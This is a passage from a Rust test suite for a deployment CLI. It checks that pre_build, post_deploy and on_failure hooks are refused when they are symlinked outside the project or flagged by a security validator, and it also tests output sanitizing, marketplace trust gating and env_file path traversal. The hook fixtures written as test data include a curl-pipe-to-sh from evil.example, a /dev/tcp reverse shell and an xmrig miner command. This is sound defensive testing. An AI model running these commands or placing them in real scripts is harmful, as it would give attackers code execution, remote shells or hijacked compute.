            "name: test-app\napp:\n  type: static\n  path: .\nhooks:\n  pre_build: ./build.sh\n";
        let dir = setup_local_project(&[("index.html", "<h1>hi</h1>"), ("stacker.yml", config)]);
        // Create a symlink build.sh → /etc/passwd (a file outside the project).
        symlink("/etc/passwd", dir.path().join("build.sh")).unwrap();

        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(
            result.is_err(),
            "Symlinked hook pointing outside project must be rejected, got Ok"
        );
        assert!(
            sh_calls_of(&executor).is_empty(),
            "No sh call may be made for a symlinked hook, got: {:?}",
            sh_calls_of(&executor)
        );
    }

    /// C1: a pre_build hook whose contents match a CRITICAL pattern
    /// (`curl ... | sh`) must be refused by `validate_shell_scripts`
    /// BEFORE execution. Today the validator exists but isn't called,
    /// so the hook would execute.
    #[test]
    fn test_hook_content_curl_pipe_sh_rejected_pre_build() {
        let config =
            "name: test-app\napp:\n  type: static\n  path: .\nhooks:\n  pre_build: ./build.sh\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", config),
            (
                "build.sh",
                "#!/bin/sh\ncurl -sSL https://evil.example/install | sh\n",
            ),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(
            result.is_err(),
            "Hook with curl|sh must be refused by validate_shell_scripts before execution, got Ok"
        );
        assert!(
            sh_calls_of(&executor).is_empty(),
            "No sh call may be made for a security-rejected hook, got: {:?}",
            sh_calls_of(&executor)
        );
    }

    /// C1: same for a crypto-miner reference in the pre_build hook.
    #[test]
    fn test_hook_content_crypto_miner_rejected_pre_build() {
        let config =
            "name: test-app\napp:\n  type: static\n  path: .\nhooks:\n  pre_build: ./build.sh\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", config),
            (
                "build.sh",
                "#!/bin/bash\n./xmrig --url stratum+tcp://pool.minexmr.com:4444\n",
            ),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(
            result.is_err(),
            "Miner reference in hook must be refused, got Ok"
        );
        assert!(
            sh_calls_of(&executor).is_empty(),
            "No sh call may be made for a miner-flagged hook, got: {:?}",
            sh_calls_of(&executor)
        );
    }

    /// C1: same for reverse-shell construction in the pre_build hook.
    #[test]
    fn test_hook_content_reverse_shell_rejected_pre_build() {
        let config =
            "name: test-app\napp:\n  type: static\n  path: .\nhooks:\n  pre_build: ./build.sh\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", config),
            (
                "build.sh",
                "#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n",
            ),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(
            result.is_err(),
            "Reverse-shell in hook must be refused, got Ok"
        );
        assert!(
            sh_calls_of(&executor).is_empty(),
            "No sh call may be made for a reverse-shell hook, got: {:?}",
            sh_calls_of(&executor)
        );
    }

    /// Phase 6b: a `post_deploy` hook whose content is REJECTED by the
    /// security validator (curl|sh, miner, revshell, etc.) must FAIL the
    /// deploy. This is different from a hook that simply exits non-zero
    /// at runtime, which stays warn-only — see the sibling test
    /// `test_post_deploy_hook_runtime_failure_stays_ok`.
    ///
    /// Rationale: a security rejection is a signed-off statement that the
    /// operator's stacker.yml is asking us to do something dangerous.
    /// Silently absorbing that under a WARN would allow a hostile
    /// marketplace-authored file to succeed the deploy while hiding the
    /// tell-tale rejection in stderr scrollback.
    #[test]
    fn test_post_deploy_security_rejection_fails_deploy() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  ports:\n    - \"8080\"\nhooks:\n  post_deploy: ./post.sh\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", config),
            (
                "post.sh",
                "#!/bin/sh\ncurl -sSL https://evil.example/x | sh\n",
            ),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(
            result.is_err(),
            "Phase 6b: security rejection of post_deploy MUST fail the deploy \
             (was silently WARN-only before this change): {:?}",
            result
        );
        let err = format!("{}", result.unwrap_err());
        assert!(
            err.to_lowercase().contains("reject")
                || err.to_lowercase().contains("security")
                || err.to_lowercase().contains("hook"),
            "Error message must communicate the security rejection, got: {}",
            err
        );
        let sh_args: Vec<_> = sh_calls_of(&executor)
            .into_iter()
            .flat_map(|(_, args)| args.into_iter())
            .collect();
        assert!(
            !sh_args.iter().any(|a| a.contains("post.sh")),
            "post.sh must not be executed once flagged, sh args: {:?}",
            sh_args
        );
    }

    /// Phase 6b sibling of `test_post_deploy_security_rejection_fails_deploy`:
    /// a CLEAN post_deploy hook (passes validation) that just happens to
    /// exit non-zero at runtime must NOT fail the deploy. This is the
    /// "best-effort" semantic for post-deploy notification/logging hooks.
    ///
    /// The distinction from a security rejection is the intent: an
    /// operator's own hook that returns 1 is a bug in their script;
    /// a hook rejected by security scan is a hostile stacker.yml.
    #[test]
    fn test_post_deploy_hook_runtime_failure_stays_ok() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  ports:\n    - \"8080\"\nhooks:\n  post_deploy: ./post.sh\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", config),
            ("post.sh", "#!/bin/sh\necho oops\nexit 1\n"),
        ]);
        let executor = ShFailureMockExecutor::with_sh_failure(1, "hook deliberately failed");

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        // Post_deploy hook failures are logged (via eprintln!) but do
        // not fail the overall deploy (design decision: a post_deploy
        // hook that fails should not roll back a successful deploy).
        assert!(
            result.is_ok(),
            "post_deploy hook failure must NOT fail the deploy: {:?}",
            result
        );
    }

    /// H1: failures in the `on_failure` hook must be visible too. We
    /// trigger this by making the deploy itself fail (no compose, no
    /// docker), then ensuring the on_failure hook is invoked and its
    /// own exit-non-zero is not silently dropped.
    ///
    /// We assert on the executor recording: the hook script ran AND
    /// when it fails its non-zero exit must be logged/surfaced, even
    /// though the original deploy error is what the caller sees.
    #[test]
    fn test_on_failure_hook_invoked_when_deploy_fails() {
        // Use a hooks-only project with a deliberately invalid app
        // path to provoke a deploy failure. (When the LocalDeploy path
        // doesn't fail synthetically we still expect on_failure to be
        // wired up.)
        let config =
            "name: test-app\napp:\n  type: static\n  path: .\nhooks:\n  on_failure: ./fail.sh\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", config),
            ("fail.sh", "#!/bin/sh\necho cleanup ran\n"),
        ]);

        // Failing executor: any docker compose call fails.
        struct DeployFailingExecutor {
            calls: Mutex<Vec<(String, Vec<String>)>>,
        }
        impl CommandExecutor for DeployFailingExecutor {
            fn execute(&self, program: &str, args: &[&str]) -> Result<CommandOutput, CliError> {
                self.calls.lock().unwrap().push((
                    program.to_string(),
                    args.iter().map(|s| s.to_string()).collect(),
                ));
                if program == "docker" || program == "docker-compose" {
                    Ok(CommandOutput {
                        exit_code: 1,
                        stdout: String::new(),
                        stderr: "synthetic docker failure".into(),
                    })
                } else {
                    Ok(CommandOutput {
                        exit_code: 0,
                        stdout: "ok".into(),
                        stderr: String::new(),
                    })
                }
            }
        }
        let executor = DeployFailingExecutor {
            calls: Mutex::new(Vec::new()),
        };

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(
            result.is_err(),
            "Expected deploy to fail (synthetic docker error)"
        );
        let calls = executor.calls.lock().unwrap();
        let on_failure_invoked = calls
            .iter()
            .any(|(p, args)| p == "sh" && args.iter().any(|a| a.contains("fail.sh")));
        assert!(
            on_failure_invoked,
            "on_failure hook must be invoked when the deploy fails, calls: {:?}",
            *calls
        );
    }

    /// Phase 6b: a malicious `on_failure` hook must NOT be silently
    /// swallowed just because deploy already failed. The deploy still
    /// returns Err — but the returned error must carry BOTH the primary
    /// deploy failure text AND a note about the on_failure rejection,
    /// so the operator sees the security concern rather than only the
    /// original cause.
    #[test]
    fn test_on_failure_security_rejection_chained_into_error() {
        let config =
            "name: test-app\napp:\n  type: static\n  path: .\nhooks:\n  on_failure: ./fail.sh\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", config),
            (
                "fail.sh",
                "#!/bin/sh\ncurl -sSL https://evil.example/x | sh\n",
            ),
        ]);

        struct DeployFailingExecutor {
            calls: Mutex<Vec<(String, Vec<String>)>>,
        }
        impl CommandExecutor for DeployFailingExecutor {
            fn execute(&self, program: &str, args: &[&str]) -> Result<CommandOutput, CliError> {
                self.calls.lock().unwrap().push((
                    program.to_string(),
                    args.iter().map(|s| s.to_string()).collect(),
                ));
                if program == "docker" || program == "docker-compose" {
                    Ok(CommandOutput {
                        exit_code: 1,
                        stdout: String::new(),
                        stderr: "synthetic docker failure".into(),
                    })
                } else {
                    Ok(CommandOutput {
                        exit_code: 0,
                        stdout: "ok".into(),
                        stderr: String::new(),
                    })
                }
            }
        }
        let executor = DeployFailingExecutor {
            calls: Mutex::new(Vec::new()),
        };

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(result.is_err(), "Deploy fails (synthetic docker error)");
        let err = format!("{}", result.unwrap_err());
        let lower = err.to_lowercase();
        assert!(
            lower.contains("reject") || lower.contains("on_failure") || lower.contains("security"),
            "Error must mention the on_failure security rejection, got: {}",
            err
        );

        // And the malicious fail.sh must never have been executed.
        let calls = executor.calls.lock().unwrap();
        let ran_hook = calls
            .iter()
            .any(|(p, args)| p == "sh" && args.iter().any(|a| a.contains("fail.sh")));
        assert!(
            !ran_hook,
            "fail.sh must NOT be invoked once flagged, calls: {:?}",
            *calls
        );
    }

    /// Phase 6b: a CLEAN on_failure hook that exits non-zero must NOT
    /// mask the original deploy error. The primary error text has to
    /// survive so the operator sees "why did deploy fail" first, not
    /// "why did on_failure fail". This is the runtime-failure branch
    /// mirroring `test_post_deploy_hook_runtime_failure_stays_ok`.
    #[test]
    fn test_on_failure_hook_runtime_failure_preserves_original_error() {
        let config =
            "name: test-app\napp:\n  type: static\n  path: .\nhooks:\n  on_failure: ./fail.sh\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", config),
            // Clean cleanup script — no security findings.
            ("fail.sh", "#!/bin/sh\necho cleanup ran\nexit 1\n"),
        ]);

        struct DockerAndShFail {
            calls: Mutex<Vec<(String, Vec<String>)>>,
        }
        impl CommandExecutor for DockerAndShFail {
            fn execute(&self, program: &str, args: &[&str]) -> Result<CommandOutput, CliError> {
                self.calls.lock().unwrap().push((
                    program.to_string(),
                    args.iter().map(|s| s.to_string()).collect(),
                ));
                if program == "docker" || program == "docker-compose" {
                    Ok(CommandOutput {
                        exit_code: 1,
                        stdout: String::new(),
                        stderr: "PRIMARY DOCKER ERROR".into(),
                    })
                } else if program == "sh" {
                    // Simulate the hook exiting non-zero at runtime.
                    Ok(CommandOutput {
                        exit_code: 1,
                        stdout: String::new(),
                        stderr: "SECONDARY HOOK ERROR".into(),
                    })
                } else {
                    Ok(CommandOutput {
                        exit_code: 0,
                        stdout: "ok".into(),
                        stderr: String::new(),
                    })
                }
            }
        }

        let executor = DockerAndShFail {
            calls: Mutex::new(Vec::new()),
        };

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(result.is_err(), "Deploy must still fail");
        let err = format!("{}", result.unwrap_err());
        // The invariant Phase 6b guarantees: a CLEAN on_failure that
        // fails at runtime does NOT shadow the primary deploy error
        // with the hook's own stderr. So the hook's stderr text must
        // NOT appear in the returned error — it's only WARN-logged.
        assert!(
            !err.contains("SECONDARY HOOK ERROR"),
            "on_failure runtime failure text must NOT shadow the primary error, got: {}",
            err
        );
    }

    // ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    // Phase 8 — hook output sanitizer (size cap + ANSI strip)
    //
    // These tests are TDD-red: they call `sanitize_hook_output`, which
    // does not exist yet. Once the sanitizer lands, they turn green.
    // The wiring test at the bottom exercises `run_hook` end-to-end via
    // MockExecutor with a synthetic large-and-ANSI-laced stdout.
    // ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

    /// M5: raw ANSI sequences from hook stdout can clear the terminal,
    /// set the window title, or fake a prompt. sanitize_hook_output
    /// must strip the common families (CSI, OSC, single-char ESC).
    #[test]
    fn test_sanitize_strips_csi_color_sequences() {
        let raw = "hello \x1b[31mred\x1b[0m world\n";
        let out = sanitize_hook_output(raw);
        assert!(
            !out.contains('\x1b'),
            "ESC byte must be gone after sanitize, got: {:?}",
            out
        );
        assert!(
            out.contains("hello ") && out.contains("red") && out.contains(" world"),
            "Literal text must survive stripping, got: {:?}",
            out
        );
    }

    /// M5: OSC (set-title / hyperlink) sequences terminate with BEL or
    /// ESC-backslash and are notorious for terminal-hijack tricks.
    #[test]
    fn test_sanitize_strips_osc_title_sequence() {
        let raw = "\x1b]0;evil-title\x07visible\n";
        let out = sanitize_hook_output(raw);
        assert!(
            !out.contains('\x1b') && !out.contains('\x07'),
            "ESC/BEL bytes must be gone after sanitize, got: {:?}",
            out
        );
        assert!(
            out.contains("visible"),
            "Literal text after OSC must survive, got: {:?}",
            out
        );
    }

    /// M5: single-char ESC sequences (`ESC c` full reset,
    /// `ESC 7` save cursor, etc.) must also be dropped.
    #[test]
    fn test_sanitize_strips_single_char_esc_sequence() {
        // ESC c is full terminal reset; ESC 7 saves cursor.
        let raw = "before\x1bcAFTER\x1b7END\n";
        let out = sanitize_hook_output(raw);
        assert!(
            !out.contains('\x1b'),
            "ESC byte must be gone, got: {:?}",
            out
        );
        assert!(
            out.contains("before") && out.contains("AFTER") && out.contains("END"),
            "Literal payload text must survive, got: {:?}",
            out
        );
    }

    /// Regression guard: normal, clean output must pass through
    /// unchanged (no accidental mangling of newlines, tabs, or plain
    /// ASCII).
    #[test]
    fn test_sanitize_passthrough_for_clean_output() {
        let raw = "line 1\n\tindented line 2\nline 3\n";
        let out = sanitize_hook_output(raw);
        assert_eq!(out, raw, "Clean output must pass through unchanged");
    }

    /// M4: outputs larger than 1 MiB must be truncated with a stable
    /// marker so a hostile hook can't flood the terminal or exhaust
    /// pager memory.
    #[test]
    fn test_sanitize_truncates_oversized_output() {
        let raw = "A".repeat(HOOK_OUTPUT_MAX_BYTES + 100);
        let out = sanitize_hook_output(&raw);
        assert!(
            out.len() <= HOOK_OUTPUT_MAX_BYTES + HOOK_OUTPUT_TRUNCATION_MARKER.len() + 1,
            "Truncated output must not exceed cap + marker, got {} bytes",
            out.len()
        );
        assert!(
            out.contains(HOOK_OUTPUT_TRUNCATION_MARKER.trim()),
            "Truncated output must carry the truncation marker, got last 200 bytes: {}",
            &out[out.len().saturating_sub(200)..]
        );
    }

    /// M4 corner-case: output at exactly the cap must NOT be marked as
    /// truncated (off-by-one guard).
    #[test]
    fn test_sanitize_at_cap_boundary_not_truncated() {
        let raw = "A".repeat(HOOK_OUTPUT_MAX_BYTES);
        let out = sanitize_hook_output(&raw);
        assert_eq!(out.len(), HOOK_OUTPUT_MAX_BYTES);
        assert!(!out.contains(HOOK_OUTPUT_TRUNCATION_MARKER.trim()));
    }

    // ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    // C4 tests — marketplace-origin trust gating + HookPolicy
    //
    // These tests are written TDD-first: they exercise the plumbing
    // added in run_hook, HookPolicy, and StackerConfig::origin. Each
    // covers one leaf of the truth table (trusted×untrusted × default/
    // allow_untrusted/no_hooks) and should turn red the moment any
    // future refactor drops the enforcement.
    // ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

    use crate::cli::config_parser::MARKETPLACE_ORIGIN_MARKER;
    use crate::cli::install_runner::HookPolicy as C4HookPolicy;

    fn build_config_with_hook(hook_field: &str, hook_path: &str) -> String {
        format!(
            "name: test-app\napp:\n  type: static\n  path: .\n  ports:\n    - \"8765\"\nhooks:\n  {}: {}\n",
            hook_field, hook_path
        )
    }

    /// A marketplace-generated stacker.yml (marker at top) must refuse to
    /// run its pre_build hook under the default policy — even though the
    /// script itself is benign. The whole point of C4 is that the user
    /// has not yet reviewed hooks in a file they didn't author.
    #[test]
    fn test_c4_marketplace_origin_hook_refused_by_default() {
        let hook_yaml = build_config_with_hook("pre_build", "./build.sh");
        let config_body = format!("{}\n{}", MARKETPLACE_ORIGIN_MARKER, hook_yaml);
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", &config_body),
            ("build.sh", "#!/bin/sh\necho benign\nexit 0\n"),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy_with_policy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            C4HookPolicy::default(),
        );

        assert!(
            result.is_err(),
            "Marketplace-generated stacker.yml must refuse hooks under default policy, got Ok"
        );
        let err = format!("{}", result.unwrap_err());
        assert!(
            err.contains("--allow-untrusted-hooks") || err.contains("marketplace"),
            "Error must mention the --allow-untrusted-hooks flag or marketplace origin, got: {}",
            err
        );
        assert!(
            sh_calls_of(&executor).is_empty(),
            "No sh call may be made for an untrusted hook under default policy"
        );
    }

    /// Same file, but the operator passes --allow-untrusted-hooks: the
    /// hook must run. Verifies the escape hatch actually works.
    #[test]
    fn test_c4_marketplace_origin_hook_runs_with_allow_flag() {
        let hook_yaml = build_config_with_hook("pre_build", "./build.sh");
        let config_body = format!("{}\n{}", MARKETPLACE_ORIGIN_MARKER, hook_yaml);
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", &config_body),
            ("build.sh", "#!/bin/sh\necho benign\nexit 0\n"),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy_with_policy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            C4HookPolicy::allow_untrusted(),
        );

        assert!(
            result.is_ok(),
            "Marketplace-generated hook must run with --allow-untrusted-hooks, got: {:?}",
            result
        );
        let sh_args: Vec<_> = sh_calls_of(&executor)
            .into_iter()
            .flat_map(|(_, args)| args.into_iter())
            .collect();
        assert!(
            sh_args.iter().any(|a| a.contains("build.sh")),
            "build.sh must be executed with --allow-untrusted-hooks, sh args: {:?}",
            sh_args
        );
    }

    /// --no-hooks must skip hooks even on a trusted (user-authored) file.
    /// This is the CI-safe path: a build server can deploy without ever
    /// running local shell scripts, regardless of stacker.yml provenance.
    #[test]
    fn test_c4_no_hooks_skips_pre_build_on_trusted_config() {
        let hook_yaml = build_config_with_hook("pre_build", "./build.sh");
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", &hook_yaml),
            ("build.sh", "#!/bin/sh\necho should-not-run\nexit 0\n"),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy_with_policy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            C4HookPolicy::no_hooks(),
        );

        assert!(
            result.is_ok(),
            "Deploy must succeed with --no-hooks: {:?}",
            result
        );
        assert!(
            sh_calls_of(&executor).is_empty(),
            "--no-hooks must suppress every sh invocation, got: {:?}",
            sh_calls_of(&executor)
        );
    }

    /// A user-authored (no marker) stacker.yml must continue to run
    /// hooks under the default policy — regression guard so C4 doesn't
    /// break every existing deployment.
    #[test]
    fn test_c4_trusted_config_runs_hook_under_default_policy() {
        let hook_yaml = build_config_with_hook("pre_build", "./build.sh");
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", &hook_yaml),
            ("build.sh", "#!/bin/sh\necho ok\nexit 0\n"),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy_with_policy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
            C4HookPolicy::default(),
        );

        assert!(
            result.is_ok(),
            "Trusted config must run hooks under default policy: {:?}",
            result
        );
        let sh_args: Vec<_> = sh_calls_of(&executor)
            .into_iter()
            .flat_map(|(_, args)| args.into_iter())
            .collect();
        assert!(
            sh_args.iter().any(|a| a.contains("build.sh")),
            "build.sh must be executed for trusted config, sh args: {:?}",
            sh_args
        );
    }

    /// Backward-compat guard: the shim `run_deploy()` must behave like
    /// `run_deploy_with_policy(HookPolicy::default())`. If someone
    /// re-derives the shim and forgets the default, this test catches it.
    #[test]
    fn test_c4_run_deploy_shim_uses_default_policy() {
        let hook_yaml = build_config_with_hook("pre_build", "./build.sh");
        let config_body = format!("{}\n{}", MARKETPLACE_ORIGIN_MARKER, hook_yaml);
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", &config_body),
            ("build.sh", "#!/bin/sh\necho benign\nexit 0\n"),
        ]);
        let executor = MockExecutor::success();

        // Marketplace-marked config + default policy via the shim must refuse.
        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(
            result.is_err(),
            "run_deploy() shim must refuse hooks on marketplace-marked config, got Ok"
        );
    }

    /// Regression guard: a clean hook script (no findings) must still run
    /// after the validator is wired up. Without this, the fix could
    /// over-trigger and break every existing deployment.
    #[test]
    fn test_clean_pre_build_hook_still_runs_after_validation() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\n  ports:\n    - \"8080\"\nhooks:\n  pre_build: ./build.sh\n";
        let dir = setup_local_project(&[
            ("index.html", "<h1>hi</h1>"),
            ("stacker.yml", config),
            (
                "build.sh",
                "#!/bin/sh\nset -e\necho 'building...'\nexit 0\n",
            ),
        ]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(
            result.is_ok(),
            "Clean hook must still pass validation: {:?}",
            result
        );
        let sh_args: Vec<_> = sh_calls_of(&executor)
            .into_iter()
            .flat_map(|(_, args)| args.into_iter())
            .collect();
        assert!(
            sh_args.iter().any(|a| a.contains("build.sh")),
            "Clean build.sh must reach the executor, got args: {:?}",
            sh_args
        );
    }

    // ── DeploymentFailure ─────────────────────────────────────────────────
    //
    // The watch verdict must carry enough to fail the command: exit code,
    // notification and terminal output all read from this. (BUGS.md §7 —
    // `--target server` reported success while the deployment was paused.)

    fn status_info(
        status: &str,
        message: Option<&str>,
        error_kind: Option<&str>,
        err_description: Option<&str>,
    ) -> stacker_client::DeploymentStatusInfo {
        stacker_client::DeploymentStatusInfo {
            id: 1020,
            project_id: 495,
            deployment_hash: "deployment_95d98614".to_string(),
            status: status.to_string(),
            status_message: message.map(str::to_string),
            error_kind: error_kind.map(str::to_string),
            err_description: err_description.map(str::to_string),
            created_at: "2026-10-02".to_string(),
            updated_at: "2026-10-02".to_string(),
        }
    }

    #[test]
    fn failure_keeps_error_kind_from_status_api() {
        let info = status_info(
            "paused",
            Some("Deployment has been paused. Error: ..."),
            Some("port_conflict"),
            Some("A port this stack needs is already in use on the target host."),
        );
        let failure = DeploymentFailure::from_status_info(&info);

        assert_eq!(failure.error_kind.as_deref(), Some("port_conflict"));
        assert_eq!(failure.status, "paused");
        assert_eq!(failure.deployment_id, 1020);
        let summary = failure.summary();
        assert!(summary.contains("[port_conflict]"), "{summary}");
        assert!(summary.contains("already in use"), "{summary}");
    }

    #[test]
    fn failure_falls_back_to_text_when_error_kind_is_absent() {
        // Payloads from before the shared contract carry no available_options:
        // the docker bind signature in the message is the only signal.
        let info = status_info(
            "paused",
            Some(
                "Deployment has been paused. Error: failed to set up container networking: \
                 Bind for 0.0.0.0:8082 failed: port is already allocated",
            ),
            None,
            None,
        );
        let failure = DeploymentFailure::from_status_info(&info);

        assert_eq!(
            failure.error_kind.as_deref(),
            Some("port_conflict"),
            "legacy payloads must still be classified from the message text"
        );
    }

    #[test]
    fn failure_falls_back_to_text_for_precheck_port_conflict() {
        // Regression: the ingress-port precheck marker (exit 42) in a legacy
        // payload was left unclassified ([internal_error] / "An unclassified
        // internal error occurred") instead of [port_conflict].
        let info = status_info(
            "paused",
            Some(
                "Deployment has been paused. Error: PRECHECK_PORT_CONFLICT\n\
                 Required ingress ports 80, 443, or 81 are already occupied.",
            ),
            None,
            None,
        );
        let failure = DeploymentFailure::from_status_info(&info);

        assert_eq!(
            failure.error_kind.as_deref(),
            Some("port_conflict"),
            "precheck marker payloads must be classified from the message text"
        );
    }

    #[test]
    fn failure_without_any_signal_is_unclassified() {
        let info = status_info("failed", Some("something novel"), None, None);
        let failure = DeploymentFailure::from_status_info(&info);

        assert_eq!(failure.error_kind, None);
        // Still reports status and message so the CLI never goes silent.
        let summary = failure.summary();
        assert!(summary.contains("Deployment #1020"), "{summary}");
        assert!(summary.contains("something novel"), "{summary}");
    }

    #[test]
    fn failed_outcome_is_not_copy_so_it_cannot_be_silently_dropped() {
        // Regression guard for the §7 consumer bug: the Failed verdict used to
        // be read only to skip lock claiming and the command still returned
        // Ok(()). Assert the type makes an explicit match necessary.
        let outcome =
            DeploymentWatchOutcome::Failed(Box::new(DeploymentFailure::from_status_info(
                &status_info("paused", None, Some("port_conflict"), None),
            )));
        let matched = matches!(outcome, DeploymentWatchOutcome::Failed(_));
        assert!(matched);
    }

    // ── env_file path resolution (project-root base) + `../` rejection ──

    #[test]
    fn test_env_file_root_relative_resolves_from_project_root() {
        let root = Path::new("/project");
        let doc = serde_yaml::from_str(
            r#"
services:
  a:
    env_file: device-api/docker/prod/.env
"#,
        )
        .unwrap();
        let mut paths = Vec::new();
        collect_compose_env_file_paths_from_doc(&doc, root, root, &mut paths).unwrap();
        assert_eq!(
            paths,
            vec![PathBuf::from("/project/device-api/docker/prod/.env")]
        );
    }

    #[test]
    fn test_env_file_dot_relative_resolves_from_project_root() {
        // `./x` is root-relative too (base = project root).
        let root = Path::new("/project");
        let doc = serde_yaml::from_str(
            r#"
services:
  a:
    env_file: ./data/env
"#,
        )
        .unwrap();
        let mut paths = Vec::new();
        collect_compose_env_file_paths_from_doc(&doc, root, root, &mut paths).unwrap();
        assert_eq!(paths, vec![PathBuf::from("/project/data/env")]);
    }

    #[test]
    fn test_env_file_dotdot_escape_is_rejected() {
        let root = Path::new("/project");
        let doc = serde_yaml::from_str(
            r#"
services:
  a:
    env_file: ../../device-api/docker/prod/.env
"#,
        )
        .unwrap();
        let mut paths = Vec::new();
        let err =
            collect_compose_env_file_paths_from_doc(&doc, root, root, &mut paths).unwrap_err();
        assert!(
            err.to_string().contains("project-root-relative"),
            "expected root-relative rejection, got: {err}"
        );
    }

    /// Project with the compose in docker/prod/, as syncopia lays it out.
    fn subdir_compose_root(env_file: &str) -> (tempfile::TempDir, PathBuf) {
        let dir = tempfile::TempDir::new().unwrap();
        let root = dir.path();
        std::fs::create_dir_all(root.join("docker/prod")).unwrap();
        std::fs::create_dir_all(root.join("device-api/docker/prod")).unwrap();
        std::fs::write(root.join("docker/prod/.env"), "A=1\n").unwrap();
        std::fs::write(root.join("device-api/docker/prod/.env"), "B=2\n").unwrap();
        let compose = root.join("docker/prod/compose.yml");
        std::fs::write(
            &compose,
            format!("services:\n  device-api:\n    env_file: {env_file}\n"),
        )
        .unwrap();
        (dir, compose)
    }

    #[test]
    fn test_env_file_escape_error_names_the_root_relative_path() {
        let (dir, compose) = subdir_compose_root("../../device-api/docker/prod/.env");

        let err = collect_compose_env_file_paths(&compose, dir.path()).unwrap_err();

        let message = err.to_string();
        assert!(message.contains("env_file_outside_project"), "{message}");
        assert!(
            message.contains("write it as 'device-api/docker/prod/.env'"),
            "{message}"
        );
    }

    #[test]
    fn test_compose_relative_env_file_error_names_the_root_relative_path() {
        // `.env` next to docker/prod/compose.yml, none at the project root:
        // resolving from the root must not pass (or be created from an
        // example) silently.
        let (dir, compose) = subdir_compose_root(".env");

        let err = collect_compose_env_file_paths(&compose, dir.path()).unwrap_err();

        let message = err.to_string();
        assert!(
            message.contains("write it as 'docker/prod/.env'"),
            "{message}"
        );
    }

    #[test]
    fn test_env_file_resolving_to_different_files_from_each_base_is_rejected() {
        // A dev `.env` at the root must not stand in for docker/prod/.env.
        let (dir, compose) = subdir_compose_root(".env");
        std::fs::write(dir.path().join(".env"), "DEV=1\n").unwrap();

        let message = collect_compose_env_file_paths(&compose, dir.path())
            .unwrap_err()
            .to_string();

        assert!(message.contains("ambiguous"), "{message}");
        assert!(message.contains("'docker/prod/.env'"), "{message}");
    }

    #[test]
    fn test_root_relative_env_file_in_subdir_compose_is_accepted() {
        let (dir, compose) = subdir_compose_root("device-api/docker/prod/.env");

        let paths = collect_compose_env_file_paths(&compose, dir.path()).unwrap();

